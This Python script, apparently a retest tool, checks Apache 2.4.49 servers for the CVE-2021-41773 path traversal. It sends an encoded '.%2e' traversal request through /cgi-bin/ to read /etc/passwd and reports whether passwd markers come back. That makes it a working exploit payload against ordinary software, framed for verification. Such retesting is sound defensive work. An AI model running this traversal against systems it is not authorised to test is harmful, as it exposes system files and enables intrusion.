#!/usr/bin/env python3
"""Read-only retest for CVE-2021-41773 (Apache 2.4.49 path traversal)."""
import argparse, json, urllib.request, urllib.error

PATH = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
MARKERS = ("root:x:0:0:", "daemon:x:1:1:")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--timeout", type=float, default=10)
    args = ap.parse_args()
    url = args.base_url.rstrip("/") + PATH
    result = {"cve": "CVE-2021-41773", "url": url, "status": "unknown", "http_status": None, "markers": [], "response_bytes": 0}
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "GoFlow-Retest/1.0"})
        with urllib.request.urlopen(req, timeout=args.timeout) as resp:
            body = resp.read(65536).decode("utf-8", "replace")
            result["http_status"] = resp.status
            result["response_bytes"] = len(body)
            result["markers"] = [m for m in MARKERS if m in body]
            result["status"] = "confirmed" if result["markers"] else "not_confirmed"
    except urllib.error.HTTPError as e:
        result["http_status"] = e.code
        result["status"] = "not_confirmed"
    except Exception as e:
        result["status"] = "error"
        result["error"] = str(e)
        print(json.dumps(result, ensure_ascii=False, indent=2))
        return 2
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result["status"] == "confirmed" else 1

if __name__ == "__main__":
    raise SystemExit(main())
